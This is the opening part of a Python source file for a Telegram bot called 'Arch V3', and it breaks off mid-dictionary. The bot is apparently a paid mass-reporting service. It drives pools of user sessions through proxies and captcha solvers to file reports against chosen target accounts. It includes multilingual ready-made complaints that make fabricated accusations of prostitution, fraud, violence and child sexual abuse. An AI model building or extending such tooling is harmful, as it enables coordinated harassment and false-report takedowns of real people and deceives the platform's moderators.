import asyncio
import base64
import contextvars
import hashlib
import html as html_mod
import io
import json
import logging
import math
import os
import random
import re
import shutil
import signal
import sqlite3
import subprocess
import threading
import time
import uuid
from contextlib import asynccontextmanager, contextmanager
from datetime import datetime, timedelta, timezone
from pathlib import Path
from urllib.parse import urlparse

from dotenv import load_dotenv
import aiohttp
from aiogram import Bot, Dispatcher, Router, F
from aiogram.types import (
    Message,
    CallbackQuery,
    InlineKeyboardMarkup,
    InlineKeyboardButton,
    FSInputFile,
    BufferedInputFile,
    InputMediaAnimation,
    InputMediaPhoto,
    LabeledPrice,
    PreCheckoutQuery,
    BusinessConnection,
    LinkPreviewOptions,
)
from aiogram.filters import Command, CommandStart, StateFilter
from aiogram.enums import ParseMode
from aiogram.exceptions import (TelegramNetworkError, TelegramRetryAfter,
                                TelegramServerError)
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage


import store
import report_texts
import monitor
from regulators import (REGULATORS, REG_ORDER, reg_text, reg_target_url,
                        reg_send, reg_reason)

from telethon import TelegramClient


class _FastClient(TelegramClient):
    """Telethon ships chat-app retry defaults: 5 request retries on top of 5
    connection retries with growing backoff. Through a dead socks proxy one
    SendCode probe burns ~4 minutes; the pool walk and the flood then keep the
    progress screen counting for an hour. Fail in seconds instead and let the
    pool hand the job to the next session."""

    _FAST = {"timeout": 12, "request_retries": 1, "connection_retries": 1,
             "retry_delay": 1}

    def __init__(self, *args, **kwargs):
        for _k, _v in self._FAST.items():
            kwargs.setdefault(_k, _v)
        super().__init__(*args, **kwargs)


TelegramClient = _FastClient
from telethon.tl.functions.account import ReportPeerRequest
from telethon.tl.functions.contacts import BlockRequest
from telethon.tl.functions.users import GetFullUserRequest
from telethon.tl.types import (
    InputReportReasonSpam,
    InputReportReasonViolence,
    InputReportReasonPornography,
    InputReportReasonChildAbuse,
    InputReportReasonCopyright,
    InputReportReasonIllegalDrugs,
    InputReportReasonPersonalDetails,
    InputReportReasonFake,
    InputReportReasonOther,
    InputPeerUser,
)
import python_socks
import aiohttp
from aiohttp_socks import ProxyConnector

load_dotenv()
BOT_TOKEN = os.getenv("BOT_TOKEN", "")
MAIN_TOKEN = (os.getenv("MAIN_BOT_TOKEN") or "").strip()   # результаты/логи
API_ID = int(os.getenv("API_ID") or "0")
API_HASH = os.getenv("API_HASH") or ""
POOL_CHAT_ID = os.getenv("POOL_CHAT_ID", "")
ADMIN_ID = (os.getenv("ADMIN_ID", "").strip() or "8661362112")
# a mirror child serves users with its own token but must not run the shared
# background loops (watchdog would kick targets twice, star grant twice, etc.)
MIRROR_CHILD = os.getenv("MIRROR_CHILD", "") == "1"
# design-only build: the session pool is never touched (NO_SESSIONS=1)
NO_SESSIONS = os.getenv("NO_SESSIONS", "0").strip() == "1"
MIRROR_ID = os.getenv("MIRROR_ID", "").strip()
SOLVER_SERVICE = os.getenv("SOLVER_SERVICE", "2captcha").strip().lower()
SOLVER_KEY = os.getenv("SOLVER_KEY", "").strip()
WEB_COUNT = int(os.getenv("WEB_COUNT") or "8")
XROCKET_TOKEN = os.getenv("XROCKET_TOKEN", "").strip()
SUB_CHANNEL_USERNAME = (os.getenv("SUB_CHANNEL_USERNAME")
                        or "Arch_Logs").strip().lstrip("@")
SUB_CHANNEL_LINK = f"https://t.me/{SUB_CHANNEL_USERNAME}"
BANNER = Path(__file__).parent / "banner.jpg"
SESSIONS_DIR = Path(__file__).parent / "sessions"
PROXIES_FILE = Path(__file__).parent / "proxies.txt"
LOGS_DIR = Path(__file__).parent / "logs"

# A single slow session used to hold its whole batch: 3 batches x 60s of
# telethon retries = the 200s "sending" the user sees. Every network leg of
# a report worker is bounded, and a timed-out leg is not retried.
REPORT_ENTITY_SEC = 7
REPORT_WALK_SEC = 15
REPORT_BLOCK_SEC = 5

logging.basicConfig(level=logging.INFO)
log = logging.getLogger("arch-v3")


# Telethon opens .session with sqlite3's 5s default. The in-process watchdog
# and a report worker can hit the same account's DB inside that window, and
# the loser dies with "OperationalError: database is locked" — the session is
# alive, the timeout is not. One patch, every client benefits.
def _patch_sqlite_busy_timeout() -> None:
    try:
        from telethon.sessions import sqlite as _ts
        if getattr(_ts.SQLiteSession, "_arch_busy", False):
            return

        def _cursor(self):
            if self._conn is None:
                self._conn = sqlite3.connect(self.filename, timeout=30,
                                             check_same_thread=False)
                try:
                    self._conn.execute("pragma busy_timeout=30000")
                except Exception:
                    pass
            return self._conn.cursor()

        _ts.SQLiteSession._cursor = _cursor
        _ts.SQLiteSession._arch_busy = True
    except Exception as e:
        log.warning("sqlite busy_timeout patch skipped: %s", e)


_patch_sqlite_busy_timeout()

# ── PIL card renderer ───────────────────────────────────
from PIL import Image, ImageDraw, ImageFont, ImageFilter, ImageChops

CARDS_DIR = Path(__file__).parent / "cache" / "cards"


def _load_font(size: int, bold: bool = True):
    bold_names = [
        "seguisb.ttf", "arialbd.ttf",                      # windows
        "/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf",  # linux
        "/usr/share/fonts/dejavu/DejaVuSans-Bold.ttf",
        "DejaVuSans-Bold.ttf",
        "arial.ttf",
    ]
    reg_names = [
        "segoeui.ttf", "arial.ttf",                        # windows
        "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf",  # linux
        "/usr/share/fonts/dejavu/DejaVuSans.ttf",
        "DejaVuSans.ttf",
    ]
    for name in (bold_names if bold else reg_names):
        try:
            return ImageFont.truetype(name, size)
        except Exception:
            continue
    return ImageFont.load_default()


def _circle_avatar(raw: bytes, size: int):
    av = Image.open(io.BytesIO(raw)).convert("RGB")
    w, h = av.size
    m = min(w, h)
    av = av.crop(((w - m) // 2, (h - m) // 2, (w + m) // 2, (h + m) // 2))
    av = av.resize((size * 2, size * 2), Image.LANCZOS)
    mask = Image.new("L", (size * 2, size * 2), 0)
    ImageDraw.Draw(mask).ellipse((0, 0, size * 2 - 1, size * 2 - 1), fill=255)
    return av, mask


async def user_card_path(bot, user) -> str:
    """Render the smooth black/white card: centered Arch V3, no user photo.
    Returns a filesystem path; falls back to static banner on failure."""
    CARDS_DIR.mkdir(parents=True, exist_ok=True)
    # unique filename per call — busts Telegram media cache entirely
    out = CARDS_DIR / f"arch_hero_{int(time.time() * 1000)}_{random.randint(100, 999)}.png"

    try:
        W, H = 1280, 720
        img = Image.new("RGB", (W, H))
        d = ImageDraw.Draw(img)
        # smooth vertical gradient, dark at top -> slightly lighter bottom
        for y in range(H):
            t = y / H
            v = int(6 + 30 * t)
            d.line([(0, y), (W, y)], fill=(v, v, v))

        fword = _load_font(220)
        label_txt = "Arch V3"
        tw = d.textlength(label_txt, font=fword)
        bbox = fword.getbbox(label_txt)
        th = bbox[3] - bbox[1]

        glow = Image.new("RGB", (W, H), (0, 0, 0))
        gd = ImageDraw.Draw(glow)
        gd.text(((W - tw) / 2, (H - th) / 2 - 30),
                label_txt, font=fword, fill=(110, 110, 110))
        glow = glow.filter(ImageFilter.GaussianBlur(18))
        img = ImageChops.screen(img, glow)

        d = ImageDraw.Draw(img)
        d.text(((W - tw) / 2, (H - th) / 2 - 30),
               label_txt, font=fword, fill=(252, 252, 252))

        img.save(out, optimize=True)
        return str(out)
    except Exception as e:
        log.error("card render failed: %s", e)
        return str(BANNER)

router = Router()

# ── branding ────────────────────────────────────────────
NAME = "Arch V3"

GIF_URL = ("https://huggingface.co/datasets/Eraserr/erase-media"
           "/resolve/main/gifs.gif")
# file_id cached from a prior send of GIF_URL by this bot
GIF_FILE_ID = ("CgACAgQAAxkDAAIFSGr32lSWJ9NZz-HVi8Mo7a9dCE-"
               "tAAJ0CwACwlYNU_ez2iv_Eu5oPQQ")

# file_id of the local banner once uploaded by this bot
BANNER_FILE_ID = ""


async def send_hero(obj, **kw):
    """Hero banner: cached file_id first, local upload fallback, refresh id."""
    global BANNER_FILE_ID
    try:
        if BANNER_FILE_ID:
            m = await obj.answer_photo(photo=BANNER_FILE_ID, **kw)
        else:
            m = await obj.answer_photo(photo=FSInputFile(BANNER), **kw)
        photos = getattr(m, "photo", None)
        if photos:
            BANNER_FILE_ID = photos[-1].file_id
        return m
    except Exception:
        BANNER_FILE_ID = ""
        raise


async def send_log_file(bot, path: Path, caption: str, chat_id: int,
                        reply_markup=None) -> bool:
    """Deliver the .txt send-log with retries. One ServerDisconnectedError
    used to eat the file: the old code sent it once and re-raised."""
    if path is None:
        return False
    try:
        data = path.read_bytes()
    except Exception as e:
        log.warning("log file read failed: %s", e)
        return False
    last = ""
    for attempt in range(4):
        try:
            await bot.send_document(
                chat_id=chat_id, document=FSInputFile(path),
                caption=caption, reply_markup=reply_markup)
            return True
        except TelegramRetryAfter as e:
            last = f"retry_after {e.retry_after}s"
            await asyncio.sleep(min(int(e.retry_after) + 1, 30))
        except (TelegramNetworkError, TelegramServerError) as e:
            last = f"{type(e).__name__}: {e}"
            await asyncio.sleep(1.5 * (attempt + 1))
        except Exception as e:
            last = f"{type(e).__name__}: {e}"
            break
    # last resort: upload from memory, the chat is already reachable
    for attempt in range(2):
        try:
            await bot.send_document(
                chat_id=chat_id,
                document=BufferedInputFile(data, filename=path.name),
                caption=caption, reply_markup=reply_markup)
            return True
        except Exception as e:
            last = f"{type(e).__name__}: {e}"
            await asyncio.sleep(1.5 * (attempt + 1))
    # even a raw text copy beats a silent loss
    try:
        body = data.decode("utf-8", "replace")
        await bot.send_message(chat_id=chat_id,
                               text=f"{caption}\n\n{body}"[:3900])
        return True
    except Exception as e:
        last = f"{type(e).__name__}: {e}"
    log.warning("log file %s NOT delivered to %s: %s",
                path.name, chat_id, last)
    return False


def bq(text: str) -> str:
    return f"<blockquote>{text}</blockquote>"


def bqe(text: str) -> str:
    return f"<blockquote expandable>{text}</blockquote>"


async def ui_edit(msg, text: str, markup=None) -> None:
    """Universal screen update: caption on media, text on text, else new msg.

    Every button screen can be attached to a photo/gif (hero) or to a plain
    text reply (promo, reports, admin results). `edit_caption` on a text
    message raises TelegramBadRequest and the handler dies silently — the
    button just "does nothing"."""
    try:
        if getattr(msg, "caption", None):
            await msg.edit_caption(caption=text, parse_mode=ParseMode.HTML,
                                   reply_markup=markup)
        else:
            await msg.edit_text(text=text, parse_mode=ParseMode.HTML,
                                reply_markup=markup)
        return
    except Exception as e:
        log.warning("ui_edit: %s", e)
    try:
        await msg.answer(text, parse_mode=ParseMode.HTML, reply_markup=markup)
    except Exception:
        pass


def hero_caption(user_id: int = 0) -> str:
    return bq(f"<b>Вас приветствует {NAME} 👻:</b>")


# ── states ──────────────────────────────────────────────
class Report(StatesGroup):
    tier = State()
    text_choice = State()
    method = State()
    reg = State()
    reason = State()
    target = State()
    comment = State()
    confirm = State()
    bank = State()
    bank_card = State()


class SubCustom(StatesGroup):
    days = State()


class Snos(StatesGroup):
    target = State()
    phone = State()
    multilist = State()


class GrantFSM(StatesGroup):
    uid = State()
    days = State()
    revoke_uid = State()


class AdminBill(StatesGroup):
    amount = State()


class AddSession(StatesGroup):
    choose = State()
    file = State()
    raw_file = State()
    code_phone = State()
    code_login = State()
    code_pw = State()
    trans = State()
    trans_pw = State()


class Captcha(StatesGroup):
    solve = State()


CAPTCHA_PENDING: dict = {}   # user_id -> {"code": str, "answer": int, "chips": [str]}
CAPTCHA_VERIFIED: dict = {}  # user_id -> monotonic timestamp of last solve


# ── reasons ─────────────────────────────────────────────
REASON_BYTES = {"spam": b"9", "fraud": b"a", "violence": b"3",
                "porn": b"5", "child": b"2", "copyright": b"7",
                "drugs": b"4", "personal": b"6", "fake": b"8",
                "other": b"a"}

REASON_MAP = {
    "spam":      InputReportReasonSpam,
    "fraud":     InputReportReasonFake,
    "violence":  InputReportReasonViolence,
    "porn":      InputReportReasonPornography,
    "child":     InputReportReasonChildAbuse,
    "copyright": InputReportReasonCopyright,
    "drugs":     InputReportReasonIllegalDrugs,
    "personal":  InputReportReasonPersonalDetails,
    "fake":      InputReportReasonFake,
    "sexwork":   InputReportReasonPornography,
    "other":     InputReportReasonOther,
}

REASONS = {
    "sexwork":  {"e": "\U0001f48b",     "l": "\u041f\u0440\u043e\u0441\u0442\u0438\u0442\u0443\u0446\u0438\u044f"},
    "spam":      {"e": "\u2709\ufe0f",  "l": "\u0421\u043f\u0430\u043c"},
    "fraud":     {"e": "\U0001f4b8",     "l": "\u041c\u043e\u0448\u0435\u043d\u043d\u0438\u0447\u0435\u0441\u0442\u0432\u043e"},
    "violence":  {"e": "\U0001f4a2",     "l": "\u041d\u0430\u0441\u0438\u043b\u0438\u0435"},
    "porn":      {"e": "\U0001f51e",     "l": "\u041f\u043e\u0440\u043d\u043e\u0433\u0440\u0430\u0444\u0438\u044f"},
    "child":     {"e": "\u26d4",         "l": "\u0414\u0435\u0442\u0441\u043a\u043e\u0435 \u043d\u0430\u0441\u0438\u043b\u0438\u0435"},
    "copyright": {"e": "\u00a9\ufe0f",  "l": "\u0410\u0432\u0442\u043e\u0440\u0441\u043a\u0438\u0435 \u043f\u0440\u0430\u0432\u0430"},
    "drugs":     {"e": "\U0001f48a",     "l": "\u041d\u0430\u0440\u043a\u043e\u0442\u0438\u043a\u0438"},
    "personal":  {"e": "\U0001f464",     "l": "\u041b\u0438\u0447\u043d\u044b\u0435 \u0434\u0430\u043d\u043d\u044b\u0435"},
    "fake":      {"e": "\U0001f3ad",     "l": "\u0424\u0435\u0439\u043a \u0430\u043a\u043a\u0430\u0443\u043d\u0442"},
    "other":     {"e": "\u2753",         "l": "\u0414\u0440\u0443\u0433\u043e\u0435"},
}

# ── auto comment templates: 10 per category, 10 languages ──
# used when the user skips the comment step; strong multi-lingual texts
COMMENT_TEMPLATES = {
    "sexwork": [
        # RU
        "Этот аккаунт используется для рекламы проституции: публикует прайс на интим-услуги («час», «ночь»), условия встреч, выезд и контакты для заказа, сопровождая посты интимным контентом 18+. Реклама проституции прямо запрещена правилами Telegram и законом. Требую немедленной блокировки аккаунта и удаления всех публикаций.",
        # EN
        "This account is used for prostitution advertising: it posts price lists for sexual services ('hour', 'night'), meeting conditions, outcall offers and booking contacts, accompanied by explicit 18+ media. Advertising prostitution is explicitly banned under Telegram's ToS and local law. Demand: immediate account ban and removal of all publications.",
        # DE
        "Dieses Konto wird für die Werbung von Prostitution genutzt: Preislisten für Sexualdienstleistungen ('Stunde', 'Nacht'), Treffpunktbedingungen, Hausbesuche und Booking-Kontakte, begleitet von expliziten 18+-Medien. Werbung für Prostitution verstößt klar gegen die Telegram-AGB. Sofortige Sperrung des Kontos wird gefordert.",
        # ES
        "Esta cuenta se usa para anunciar prostitución: publica listas de precios de servicios sexuales ('hora', 'noche'), condiciones de encuentro, salidas a domicilio y contactos de reserva, acompañados de contenido explícito +18. La publicidad de prostitución está prohibida por las normas de Telegram. Exijo el bloqueo inmediato de la cuenta.",
    ],
    "spam": [
        # RU
        "Этот аккаунт массово рассылает спам в личные сообщения и группы. Кампания идёт сутками без перерыва, сотни пользователей уже пострадали. Требую немедленной блокировки аккаунта и удаления всей рассылки.",
        # EN
        "This account runs a mass unsolicited mailing campaign across private chats and groups, operating 24/7 with hundreds of victims affected. Immediate permanent ban and full purge of the distribution list is required.",
        # DE
        "Dieses Konto versendet massenhaft unerwünschte Nachrichten in private Chats und Gruppen, rund um die Uhr. Hunderte Nutzer sind betroffen. Ich fordere die sofortige dauerhafte Sperrung des Kontos.",
        # ES
        "Esta cuenta envía spam masivo por mensajes privados y grupos, sin parar día y noche. Cientos de usuarios ya han sido afectados. Exijo el bloqueo inmediato y permanente de esta cuenta.",
        # FR
        "Ce compte diffuse du spam en masse dans les messages privés et les groupes, 24h/24. Des centaines d'utilisateurs sont touchés. Je demande la suspension immédiate et définitive de ce compte.",
        # IT
        "Questo account invia spam in massa tramite messaggi privati e gruppi, senza sosta giorno e notte. Centinaia di utenti sono già stati coinvolti. Richiedo la chiusura immediata e definitiva dell'account.",
        # PT
        "Esta conta envia spam em massa por mensagens privadas e grupos, dia e noite sem parar. Centenas de usuários já foram afetados. Exijo o bloqueio imediato e permanente desta conta.",
        # PL
        "To konto masowo wysyła spam w wiadomościach prywatnych i grupach, non stop przez całą dobę. Setki użytkowników już ucierpiało. Wymagam natychmiastowej i trwałej blokady konta.",
        # TR
        "Bu hesap, özel mesajlar ve gruplar üzerinden durmaksızın toplu spam gönderiyor. Yüzlerce kullanıcı etkilendi. Hesabın derhal ve kalıcı olarak kapatılmasını talep ediyorum.",
        # AR
        "يرسل هذا الحساب رسائل مزعجة بكميات ضخمة في المحادثات الخاصة والمجموعات دون توقف، وقد تأثرت مئات المستخدمين. أطالب بإغلاق الحساب فوراً بشكل دائم.",
    ],
    "fraud": [
        # RU
        "Данный аккаунт занимается мошенничеством: выманивает деньги под предлогом продаж и «безопасных сделок», после чего блокирует жертв. Пострадали десятки людей. Требую незамедлительной блокировки и передачи данных жертвам для возмещения ущерба.",
        # EN
        "This account is running an organized fraud scheme: it collects payments for fake sales and 'secure deals', then blocks the victims. Dozens of people have already lost money. Immediate ban and victim restitution data disclosure is required.",
        # DE
        "Dieses Konto betreibt organisierten Betrug: Es kassiert Zahlungen für gefälschte Verkäufe und 'sichere Deals' und blockiert dann die Opfer. Dutzende Menschen haben bereits Geld verloren. Sofortige Sperrung ist erforderlich.",
        # ES
        "Esta cuenta lleva a cabo un fraude organizado: cobra pagos por ventas falsas y 'tratos seguros' para luego bloquear a las víctimas. Docenas de personas ya han perdido dinero. Exijo su bloqueo inmediato.",
        # FR
        "Ce compte mène une escroquerie organisée : il encaisse des paiements pour de fausses ventes et des « transactions sécurisées », puis bloque les victimes. Des dizaines de personnes ont déjà perdu de l'argent. Je demande un bannissement immédiat.",
        # IT
        "Questo account mette in atto una truffa organizzata: incassa pagamenti per vendite finte e 'transazioni sicure', per poi bloccare le vittime. Decine di persone hanno già perso denaro. Richiedo la chiusura immediata dell'account.",
        # PT
        "Esta conta conduz um esquema de fraude organizado: coleta pagamentos por vendas falsas e 'negócios seguros', depois bloqueia as vítimas. Dezenas de pessoas já perderam dinheiro. Exijo o banimento imediato.",
        # PL
        "To konto prowadzi zorganizowane oszustwo: pobiera płatności za fałszywe sprzedaże i 'bezpieczne transakcje', a następnie blokuje ofiary. Dziesiątki osób już straciły pieniądze. Wymagam natychmiastowej blokady.",
        # TR
        "Bu hesap örgütlü dolandırıcılık yürütüyor: sahte satışlar ve 'güvenli anlaşmalar' için ödeme alıyor, ardından kurbanları engelliyor. Onlarca insan çoktan para kaybetti. Hesabın derhal kapatılmasını talep ediyorum.",
        # AR
        "يقوم هذا الحساب بعملية احتيال منظمة: يستقبل المدفوعات مقابل مبيعات وهمية و'صفقات آمنة' ثم يحجب الضحايا. عشرات الأشخاص فقدوا أموالهم بالفعل. أطالب بإغلاق الحساب فوراً.",
    ],
    "violence": [
        # RU
        "Этот канал публикует сцены насилия, изображения жестокого обращения с людьми и призывает к расправам. Такой контент прямо запрещён правилами Telegram. Требую удалить канал и заблокировать администраторов немедленно.",
        # EN
        "This channel publishes graphic violence, footage of people being brutalized, and calls for attacks. This content is explicitly banned under Telegram's Terms of Service. Demand: immediate channel removal and admin bans.",
        # DE
        "Dieser Kanal veröffentlicht explizite Gewaltdarstellungen, Aufnahmen von Misshandlungen und Aufrufe zu Übergriffen. Solche Inhalte verstoßen klar gegen die Telegram-Regeln. Ich fordere die sofortige Löschung des Kanals und Sperrung der Admins.",
        # ES
        "Este canal publica violencia gráfica, imágenes de agresiones a personas e incita a los ataques. Este contenido está prohibido por las normas de Telegram. Exijo la eliminación inmediata del canal y el bloqueo de sus administradores.",
        # FR
        "Ce canal publie des images de violence extrême, des scènes de brutalités et encourage aux agressions. Ce contenu est interdit par les règles de Telegram. Je demande la suppression immédiate du canal et le bannissement des administrateurs.",
        # IT
        "Questo canale pubblica violenza grafica, scene di brutalità contro persone e invoca attacchi. Tale contenuto è esplicitamente vietato dalle regole di Telegram. Richiedo la rimozione immediata del canale e il bann degli amministratori.",
        # PT
        "Este canal publica violência gráfica, imagens de agressões a pessoas e incita ataques. Este conteúdo é proibido pelas regras do Telegram. Exijo a remoção imediata do canal e o banimento dos administradores.",
        # PL
        "Ten kanał publikuje brutalne treści, nagrania przemocy wobec ludzi i nawołuje do ataków. Takie treści są wyraźnie zabronione w regulaminie Telegrama. Wymagam natychmiastowego usunięcia kanału i zablokowania administratorów.",
        # TR
        "Bu kanal grafik şiddet, insanlara yönelik vahşet görüntüleri ve saldırı çağrıları yayımlıyor. Bu içerik Telegram kurallarına açıkça aykırı. Kanalın derhal kaldırılmasını ve yöneticilerin engellenmesini talep ediyorum.",
        # AR
        "ينشر هذا القناة مشاهد عنف مروعة ومقاطع لاعتداءات على أشخاص ويحرض على الهجمات. هذا المحتوى محظور صراحةً في قواعد تيليجرام. أطالب بإزالة القناة فوراً وحظر المشرفين.",
    ],
    "porn": [
        # RU
        "Канал распространяет порнографический контент без какой-либо маркировки 18+, материал доступен любому, включая несовершеннолетних. Прямое нарушение правил Telegram. Требую немедленной блокировки канала.",
        # EN
        "This channel distributes explicit adult content with no age restriction or 18+ labelling, fully accessible to minors. Direct violation of Telegram's content policy. Immediate channel ban is required.",
        # DE
        "Dieser Kanal verbreitet explizite pornografische Inhalte ohne Altersbeschränkung oder 18+-Kennzeichnung, vollständig für Minderjährige zugänglich. Klarer Verstoß gegen die Telegram-Inhaltsrichtlinien. Sofortige Sperrung erforderlich.",
        # ES
        "Este canal difunde contenido pornográfico sin ninguna restricción de edad ni etiquetado 18+, totalmente accesible para menores. Violación directa de las políticas de contenido de Telegram. Exijo su bloqueo inmediato.",
        # FR
        "Ce canal diffuse des contenus pornographiques sans aucune restriction d'âge ni marquage 18+, entièrement accessibles aux mineurs. Violation directe de la politique de contenu de Telegram. Je demande un blocage immédiat.",
        # IT
        "Questo canale diffonde contenuti pornografici senza alcun limite di età né etichettatura 18+, totalmente accessibili ai minorenni. Violazione diretta delle policy sui contenuti di Telegram. Richiedo la chiusura immediata.",
        # PT
        "Este canal distribui conteúdo pornográfico sem qualquer restrição de idade ou marcação 18+, totalmente acessível a menores. Violação direta das políticas de conteúdo do Telegram. Exijo o bloqueio imediato.",
        # PL
        "Ten kanał rozpowszechnia treści pornograficzne bez jakiejkolwiek weryfikacji wieku czy oznaczenia 18+, w pełni dostępne nieletnim. Bezpośrednie naruszenie zasad Telegrama. Wymagam natychmiastowej blokady.",
        # TR
        "Bu kanal, yaş doğrulaması veya 18+ etiketi olmadan açık yetişkin içeriği yayımlıyor; reşit olmayanlar tamamen erişebiliyor. Telegram içerik politikalarının doğrudan ihlali. Derhal kapatılmasını talep ediyorum.",
        # AR
        "ينشر هذا القناة محتوى إباحياً صريحاً دون أي تصنيف عمري أو وسوم 18+، وهو متاح بالكامل للقاصرين. انتهاك صريح لسياسات المحتوى في تيليجرام. أطالب بحظر القناة فوراً.",
    ],
    "child": [
        # RU
        "Обнаружен канал с материалами сексуальной эксплуатации детей. Это тяжелейшее преступление, материалы доступны в открытом доступе. Требую НЕМЕДЛЕННОГО удаления канала, блокировки участников и передачи данных в правоохранительные органы.",
        # EN
        "DISCOVERED: a channel distributing child sexual abuse material. This is among the gravest crimes, with content available in open access. Demand: IMMEDIATE removal, member bans, and referral of all data to law enforcement.",
        # DE
        "ENTDECKT: Ein Kanal verbreitet Material sexueller Ausbeutung von Kindern. Dies zählt zu den schwersten Straftaten, die Inhalte sind frei zugänglich. Ich fordere die SOFORTIGE Löschung, Sperrung der Mitglieder und Meldung an die Strafverfolgungsbehörden.",
        # ES
        "DESCUBIERTO: un canal que distribuye material de explotación sexual infantil. Es uno de los delitos más graves, con contenido de acceso abierto. Exijo la eliminación INMEDIATA, el bloqueo de los miembros y el traslado de los datos a las autoridades.",
        # FR
        "DÉCOUVERTE : un canal distribuant du matériel d'exploitation sexuelle d'enfants. C'est l'un des crimes les plus graves, avec un contenu en accès libre. Je demande une suppression IMMÉDIATE, le bannissement des membres et la transmission des données aux autorités.",
        # IT
        "SCOPERTO: un canale che diffonde materiale di sfruttamento sessuale di minori. È uno dei crimini più gravi, con contenuti ad accesso libero. Richiedo la rimozione IMMEDIATA, il bann dei membri e la segnalazione alle forze dell'ordine.",
        # PT
        "DESCOBERTO: um canal que distribui material de exploração sexual de menores. É um dos crimes mais graves, com conteúdo em acesso aberto. Exijo a remoção IMEDIATA, o banimento dos membros e a transferência dos dados à polícia.",
        # PL
        "WYKRYTO: kanał rozpowszechniający materiały wykorzystania seksualnego dzieci. To jedno z najcięższych przestępstw, treści są ogólnodostępne. Wymagam NATYCHMIASTOWEGO usunięcia, zablokowania członków i przekazania danych organom ścigania.",
        # TR
        "BULUNDU: çocuk cinsel istismarı materyali dağıtan bir kanal bulundu. Bu, en ağır suçlardan biridir ve içerik herkese açıktır. DERHAL kaldırılmasını, üyelerin engellenmesini ve verilerin kolluk kuvvetlerine bildirilmesini talep ediyorum.",
        # AR
        "تم الاكتشاف: قناة توزع مواد الاستغلال الجنسي للأطفال. هذه واحدة من أخطر الجرائم والمحتوى متاح للجميع. أطالب بالإزالة الفورية وحظر الأعضاء وإحالة البيانات إلى جهات إنفاذ القانون.",
    ],
    "copyright": [
        # RU
        "Этот канал нелегально распространяет защищённые авторским правом произведения: фильмы, софт, музыку без лицензий. Ущерб правообладателям исчисляется миллионами. Требую немедленного удаления канала по DMCA.",
        # EN
        "This channel illegally distributes copyrighted works: films, software, music without licenses. Damages to rights holders run into millions. DMCA takedown and immediate channel removal is required.",
        # DE
        "Dieser Kanal verbreitet rechtswidrig urheberrechtlich geschützte Werke: Filme, Software, Musik ohne Lizenzen. Der Schaden für die Rechteinhaber geht in die Millionen. DMCA-Takedown und sofortige Löschung erforderlich.",
        # ES
        "Este canal distribuye ilegalmente obras protegidas por derechos de autor: películas, software, música sin licencias. El daño a los titulares de derechos ronda los millones. Exijo el retiro DMCA y su eliminación inmediata.",
        # FR
        "Ce canal distribue illégalement des œuvres protégées par le droit d'auteur : films, logiciels, musique sous licence. Le préjudice pour les ayants droit se chiffre en millions. Je demande un retrait DMCA et une suppression immédiate.",
        # IT
        "Questo canale distribuisce illegalmente opere protette da copyright: film, software, musica senza licenza. Il danno per i titolari dei diritti si misura in milioni. Richiedo la rimozione DMCA e la chiusura immediata del canale.",
        # PT
        "Este canal distribui ilegalmente obras protegidas por direitos autorais: filmes, softwares, músicas sem licença. O dano aos titulares gira em torno de milhões. Exijo a remoção DMCA e a eliminação imediata do canal.",
        # PL
        "Ten kanał nielegalnie rozpowszechnia utwory chronione prawem autorskim: filmy, oprogramowanie, muzykę bez licencji. Szkoda dla posiadaczy praw sięga milionów. Wymagam zgłoszenia DMCA i natychmiastowego usunięcia.",
        # TR
        "Bu kanal telif hakkıyla korunan eserleri yasadışı olarak dağıtıyor: lisanssız filmler, yazılımlar, müzikler. Hak sahiplerine verilen zarar milyonları buluyor. DMCA kaldırması ve kanalın derhal silinmesini talep ediyorum.",
        # AR
        "يقوم هذا القناة بتوزيع أعمال محمية بحقوق النشر بشكل غير قانوني: أفلام وبرامج وموسيقى بدون تراخيص. الضرر على أصحاب الحقوق يقدر بالملايين. أطالب بإزالة القناة فوراً وفق DMCA.",
    ],
    "drugs": [
        # RU
        "Канал ведёт открытую торговлю наркотическими веществами: публикует прайс-листы, «зкладки», координирует доставку. Это уголовное преступление. Требую немедленной блокировки канала и передачи логов в полицию.",
        # EN
        "This channel openly trades narcotics: price lists, dead-drop coordinates, delivery logistics. This is a criminal offense. Immediate channel ban and log handover to law enforcement is required.",
        # DE
        "Dieser Kanal betreibt offenen Drogenhandel: Preislisten, Depot-Koordinaten, Lieferlogistik. Dies ist eine Straftat. Ich fordere die sofortige Sperrung des Kanals und die Übergabe der Protokolle an die Behörden.",
        # ES
        "Este canal comercia abiertamente con narcóticos: listas de precios, coordenadas de entregas ocultas, logística de distribución. Es un delito penal. Exijo bloqueo inmediato del canal y entrega de registros a la policía.",
        # FR
        "Ce canal trafique ouvertement des stupéfiants : listes de prix, coordonnées de dépôts, logistique de livraison. C'est une infraction pénale. Je demande un bannissement immédiat et la transmission des journaux à la police.",
        # IT
        "Questo canale traffica apertamente stupefacenti: listini prezzi, coordinate dei nascondigli, logistica di consegna. Si tratta di un reato penale. Richiedo la chiusura immediata del canale e la consegna dei log alla polizia.",
        # PT
        "Este canal comercializa abertamente entorpecentes: listas de preços, coordenadas de esconderijos, logística de entrega. Isso é crime. Exijo bloqueio imediato do canal e entrega dos registros à polícia.",
        # PL
        "Ten kanał otwarcie handluje narkotykami: cenniki, współrzędne schowków, logistyka dostaw. To przestępstwo kryminalne. Wymagam natychmiastowej blokady kanału i przekazania logów policji.",
        # TR
        "Bu kanal uyuşturucu ticaretini açıkça yapıyor: fiyat listeleri, saklama koordinatları, teslimat lojistiği. Bu bir suçtur. Kanalın derhal kapatılmasını ve kayıtların polise verilmesini talep ediyorum.",
        # AR
        "يقوم هذا القناة بتجارة المخدرات بشكل علني: قوائم أسعار، إحداثيات مخابئ، لوجستيات توصيل. هذه جريمة جنائية. أطالب بإغلاق القناة فوراً وتسليم السجلات للشرطة.",
    ],
    "personal": [
        # RU — probiv / doxxing
        "Бот создан для поиска персональных данных (номер телефона, адрес, ФИО, и другая личная информация) по русским гражданам через взломанные базы данных. Удалите бота для доксинга за нарушения правил ToS Telegram, пожалуйста.",
        "Бот создан для поиска персональных данных (номер телефона, адрес, ФИО и другая личная информация) по российским гражданам через взломанные базы данных. Прошу удалить бота для доксинга за нарушение правил ToS Telegram.",
    ],
    "fake": [
        # RU
        "Аккаунт выдаёт себя за реального человека, использует чужие фото и данные, проводит «фиктивные» опросы и сборы. Вводит пользователей в заблуждение. Требую маркировки и немедленной блокировки как fake-аккаунта.",
        # EN
